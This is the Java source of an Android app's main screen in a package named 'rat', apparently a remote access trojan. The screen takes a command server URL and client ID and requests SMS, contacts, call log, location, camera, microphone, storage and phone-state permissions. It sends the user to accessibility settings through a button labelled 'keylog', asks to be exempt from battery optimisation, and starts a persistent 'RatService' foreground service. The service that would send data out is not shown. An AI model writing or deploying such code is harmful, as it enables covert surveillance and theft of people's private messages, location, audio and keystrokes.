package com.example.rat;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.widget.*;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends AppCompatActivity {
    private static final int REQ = 100;
    private EditText etServer, etClientId;
    private TextView tvStatus;

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        setContentView(R.layout.activity_main);

        etServer = findViewById(R.id.etServer);
        etClientId = findViewById(R.id.etClientId);
        tvStatus = findViewById(R.id.tvStatus);

        findViewById(R.id.btnPermissions).setOnClickListener(v -> requestPerms());
        findViewById(R.id.btnKeylog).setOnClickListener(v ->
                startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)));
        findViewById(R.id.btnBattery).setOnClickListener(v -> {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                Intent i = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                i.setData(Uri.parse("package:" + getPackageName()));
                startActivity(i);
            }
        });
        findViewById(R.id.btnConnect).setOnClickListener(v -> startService());
    }

    private void requestPerms() {
        String[] perms = {
            Manifest.permission.INTERNET,
            Manifest.permission.FOREGROUND_SERVICE,
            Manifest.permission.POST_NOTIFICATIONS,
            Manifest.permission.READ_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_EXTERNAL_STORAGE,
            Manifest.permission.WRITE_EXTERNAL_STORAGE,
            Manifest.permission.READ_PHONE_STATE
        };
        List<String> missing = new ArrayList<>();
        for (String p : perms)
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) missing.add(p);
        if (!missing.isEmpty())
            ActivityCompat.requestPermissions(this, missing.toArray(new String[0]), REQ);
        else Toast.makeText(this, "All granted", Toast.LENGTH_SHORT).show();
    }

    private void startService() {
        String server = etServer.getText().toString().trim();
        if (server.isEmpty()) {
            Toast.makeText(this, "Server URL required", Toast.LENGTH_SHORT).show();
            return;
        }
        Intent i = new Intent(this, RatService.class);
        i.putExtra("server", server);
        i.putExtra("clientId", etClientId.getText().toString().trim());
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(i);
        else startService(i);
        tvStatus.setText("Running");
        tvStatus.setTextColor(0xFF6BCB77);
    }
}
